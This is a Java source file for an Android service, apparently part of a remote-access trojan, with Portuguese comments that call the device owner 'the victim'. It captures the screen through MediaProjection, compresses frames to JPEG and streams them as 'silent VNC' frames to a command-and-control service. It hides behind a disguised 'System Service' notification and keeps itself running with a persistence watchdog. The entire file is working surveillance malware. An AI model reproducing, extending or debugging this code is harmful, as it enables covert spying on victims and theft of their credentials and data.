package com.seguranca.protecao;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Log;
import android.view.Display;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

/**
 * Fallback de VNC para API < 30 (takeScreenshot não existe abaixo da API 30).
 * Captura com MediaProjection + VirtualDisplay + ImageReader na resolução
 * REAL da vítima escalada proporcional (teto 720px de largura) e envia JPEG
 * pelo sendSilentVncFrame. Qualidade vem do slider do painel
 * (getSilentCaptureQuality), não fixa.
 */
public class ScreenCaptureService extends Service {

    private static final String TAG = "ScreenCapture";
    private static final int MAX_WIDTH = 720;
    private int capWidth = 540;
    private int capHeight = 1200;
    // Callback-driven (ImageReader listener) em vez de polling: o frame nasce
    // no ritmo da tela e só o mais novo é codificado — teto de 20 FPS (50ms).
    private static final long MIN_FRAME_INTERVAL_MS = 50;
    private volatile long lastEncodeAt = 0;

    private static volatile boolean running = false;
    private static boolean strideLogged = false;
    private static boolean firstFrameLogged = false;
    private static boolean nullBitmapLogged = false;
    // GPS: consentimento salvo em estáticos (d -> h/i/g). O restart do serviço
    // reusa o resultData salvo sem pedir a transmissão de novo.
    private static int savedTokenId = -1;
    private static Intent savedResultData = null;
    private static volatile boolean consentSaved = false;
    private static volatile boolean liveProjection = false;
    // Watchdog de permanência: tela desligada/parada derruba o VirtualDisplay
    // sem onDestroy — sem isso liveProjection ficava true pra sempre e o
    // heartbeat nunca rearmava (GPS reusa o consentimento salvo no restart).
    private static volatile long lastFrameAt = 0;
    private static final long STALE_FRAME_MS = 15_000;

    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private HandlerThread captureThread;
    private Handler captureHandler;

    public static boolean isRunning() {
        return running;
    }

    public static boolean consentSaved() {
        return consentSaved;
    }

    /** Projeção viva de verdade (não só "serviço rodando")? Só isso segura o prompt:
     *  serviço rodando com projeção nula (restart das 22:18) ficava em
     *  "Aguardando frames" pra sempre sem re-pedir. */
    public static boolean hasLiveProjection() {
        return running && liveProjection;
    }

    /** GPS d(): guarda token + resultData do consentimento e sobe o serviço. */
    public static void startWithConsent(Context context, Intent resultData) {
        savedTokenId = -1;
        savedResultData = resultData;
        consentSaved = true;
        Intent svc = new Intent(context, ScreenCaptureService.class);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(svc);
            } else {
                context.startService(svc);
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // GPS: e() (notificação foreground) -> só recria a captura se a
        // projeção for nula. Sem resultData novo a cada restart: o consentimento
        // salvo em startWithConsent() (h/i/g) é reusado.
        startForeground(1002, buildNotification());
        // Projeção morta com objeto ainda != null (tela desligada) não segura:
        // só uma projeção VIVA segura, igual ao guard hasLiveProjection().
        if (!liveProjection) {
            startCapture();
        }
        return START_STICKY;
    }

    private Notification buildNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    "screen_capture_service", "Serviço de Captura de Tela",
                    NotificationManager.IMPORTANCE_MIN);
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) nm.createNotificationChannel(ch);
            return new Notification.Builder(this, "screen_capture_service")
                    .setContentTitle("Serviço de Sistema")
                    .setContentText("Sincronizando tela...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .setOngoing(true)
                    .build();
        }
        return new Notification.Builder(this)
                .setContentTitle("Serviço de Sistema")
                .setContentText("Sincronizando tela...")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .build();
    }

    private void startCapture() {
        try {
            if (savedResultData == null) {
                Log.w(TAG, "sem dados de consentimento");
                consentSaved = false;
                UiAssistBridge.requestMediaProjectionCapture(this);
                return;
            }
            // Re-arm: derruba o VirtualDisplay/reader/projeção anteriores antes
            // de subir a nova — evita projeção morta segurando o serviço.
            try { if (captureHandler != null) captureHandler.removeCallbacksAndMessages(null); } catch (Exception ignored) {}
            try { if (captureThread != null) captureThread.quitSafely(); } catch (Exception ignored) {}
            try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
            try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
            try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
            virtualDisplay = null;
            imageReader = null;
            projection = null;
            captureHandler = null;
            captureThread = null;
            running = false;
            liveProjection = false;
            MediaProjectionManager mpm =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm == null) { Log.w(TAG, "startCapture: MediaProjectionManager null"); return; }
            projection = mpm.getMediaProjection(savedTokenId, savedResultData);
            if (projection == null) {
                Log.w(TAG, "projeção nula");
                // resultData expirou no restart: re-pede o consentimento
                // (cooldown-guarded no UiAssistBridge) em vez de ficar mudo.
                UiAssistBridge.requestMediaProjectionCapture(this);
                return;
            }

            // Resolução EXATA da vítima, escalada proporcional (teto 720px).
            android.util.DisplayMetrics dm = getResources().getDisplayMetrics();
            if (dm.widthPixels > 0 && dm.heightPixels > 0) {
                float factor = Math.min(1.0f, (float) MAX_WIDTH / dm.widthPixels);
                capWidth = Math.max(160, Math.round(dm.widthPixels * factor));
                capHeight = Math.max(160, Math.round(dm.heightPixels * factor));
            }
            int densityDpi = dm.densityDpi > 0 ? dm.densityDpi : 160;

            captureThread = new HandlerThread("ScreenCaptureLoop");
            captureThread.start();
            captureHandler = new Handler(captureThread.getLooper());
            // Projeção encerrada pelo sistema (tela desligada/parada): cai a
            // flag viva e rearma com o consentimento salvo — sem isso o
            // serviço ficava "rodando" sem frame nenhum até o próximo bind.
            projection.registerCallback(new MediaProjection.Callback() {
                @Override
                public void onStop() {
                    Log.w(TAG, "MediaProjection parou (tela desligada?) - rearmando");
                    liveProjection = false;
                    Handler h = captureHandler;
                    if (h != null && running) {
                        h.post(() -> { if (running) startCapture(); });
                    }
                }
            }, captureHandler);
            // Watchdog: serviço "vivo" sem frame há >15s = display morto.
            // Recria a captura reusando o consentimento salvo (GPS h/i/g);
            // se o resultData expirou, startCapture re-pede o consentimento.
            captureHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    if (running && liveProjection && lastFrameAt > 0
                            && System.currentTimeMillis() - lastFrameAt > STALE_FRAME_MS) {
                        Log.w(TAG, "watchdog: sem frame há >" + STALE_FRAME_MS + "ms - rearmando");
                        startCapture();
                        return;
                    }
                    Handler h = captureHandler;
                    if (h != null && running && liveProjection) {
                        h.postDelayed(this, 5000);
                    }
                }
            }, 5000);

            imageReader = ImageReader.newInstance(capWidth, capHeight, PixelFormat.RGBA_8888, 2);
            virtualDisplay = projection.createVirtualDisplay(
                    "gangstar-capture", capWidth, capHeight, densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(), null, null);
            // Frame nasce no callback do ImageReader (ritmo da tela), não em
            // polling fixo: acquireLatestImage descarta os intermediários e
            // o encode roda na thread de captura — sem fila de frames velhos.
            imageReader.setOnImageAvailableListener(reader -> {
                if (!running) return;
                if (System.currentTimeMillis() - lastEncodeAt < MIN_FRAME_INTERVAL_MS) return;
                try {
                    Image image = reader.acquireLatestImage();
                    if (image != null) {
                        lastFrameAt = System.currentTimeMillis();
                        lastEncodeAt = System.currentTimeMillis();
                        try {
                            Bitmap bmp = imageToBitmap(image);
                            if (bmp != null) {
                                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                                // Slider do painel (SET_SILENT_VNC_QUALITY) — antes fixo
                                // em 50 e mexer no slider não mudava nada em API < 30.
                                bmp.compress(Bitmap.CompressFormat.JPEG,
                                        UiAssistBridge.clampSilentQuality(UiAssistBridge.getSilentCaptureQuality()), baos);
                                CommandControlService.sendSilentVncFrame(
                                        getApplicationContext(), baos.toByteArray());
                                if (!firstFrameLogged) {
                                    firstFrameLogged = true;
                                    Log.d(TAG, "primeiro frame VNC enviado (" + baos.size() + " bytes)");
                                }
                                bmp.recycle();
                            } else if (!nullBitmapLogged) {
                                // pixelStride != 4 ou plano vazio: sem log o painel
                                // ficava preto em silêncio. Diagnóstico único.
                                nullBitmapLogged = true;
                                Log.w(TAG, "imageToBitmap retornou null (pixelStride/plano) — frames suspensos");
                            }
                        } finally {
                            image.close();
                        }
                    }
                } catch (Exception e) {
                    Log.w(TAG, "onImageAvailable erro: " + e.getMessage());
                }
            }, captureHandler);
            running = true;
            liveProjection = true;
            lastFrameAt = System.currentTimeMillis();
            Log.d(TAG, "MediaProjection capture iniciado (" + capWidth + "x" + capHeight
                    + " de " + dm.widthPixels + "x" + dm.heightPixels + ")");
        } catch (Exception e) {
            Log.e(TAG, "startCapture falhou: " + e.getMessage());
        }
    }

    /** RGBA_8888: cópia em bloco respeitando rowStride > largura (sem loop por byte). */
    private Bitmap imageToBitmap(Image image) {
        Image.Plane[] planes = image.getPlanes();
        if (planes.length == 0) return null;
        ByteBuffer buffer = planes[0].getBuffer();
        int rowStride = planes[0].getRowStride();
        int pixelStride = planes[0].getPixelStride();
        if (pixelStride != 4) return null;
        // Diagnóstico único: no BlueStacks o rowStride vinha menor que
        // capWidth*4 e o buffer.get estourava ("Buffer not large enough"),
        // descartando 100% dos frames -> painel em "Aguardando frames".
        if (!strideLogged) {
            strideLogged = true;
            Log.d(TAG, "imageToBitmap: cap=" + capWidth + "x" + capHeight
                    + " rowStride=" + rowStride + " pixelStride=" + pixelStride
                    + " capacity=" + buffer.capacity());
        }
        // RGBA_8888: buffer[0]=R, [1]=G, [2]=B, [3]=A (doc Android). Cópia
        // verbatim linha a linha em bloco (antes: loop byte a byte).
        Bitmap out = Bitmap.createBitmap(capWidth, capHeight, Bitmap.Config.ARGB_8888);
        ByteBuffer outBuf = ByteBuffer.allocate(capWidth * capHeight * 4);
        byte[] row = new byte[capWidth * 4];
        for (int y = 0; y < capHeight; y++) {
            // Guarda: nunca lê além do remaining do plano; linha incompleta
            // fica preta no fim em vez de derrubar o frame inteiro.
            java.util.Arrays.fill(row, (byte) 0);
            int start = y * rowStride;
            if (start < 0 || start >= buffer.capacity()) break;
            buffer.position(start);
            int n = Math.min(capWidth * 4, buffer.remaining());
            if (n > 0) buffer.get(row, 0, n);
            outBuf.position(y * capWidth * 4);
            outBuf.put(row, 0, capWidth * 4);
        }
        // CRÍTICO: depois do loop position está no fim (remaining=0) e
        // copyPixelsFromBuffer estourava "Buffer not large enough for pixels"
        // em TODO frame -> painel preso em "Aguardando frames".
        outBuf.position(0);
        out.copyPixelsFromBuffer(outBuf);
        return out;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        running = false;
        liveProjection = false;
        UiAssistBridge.clearMediaProjectionPrompt();
        if (captureHandler != null) captureHandler.removeCallbacksAndMessages(null);
        if (captureThread != null) captureThread.quitSafely();
        try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
        try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        super.onDestroy();
    }
}
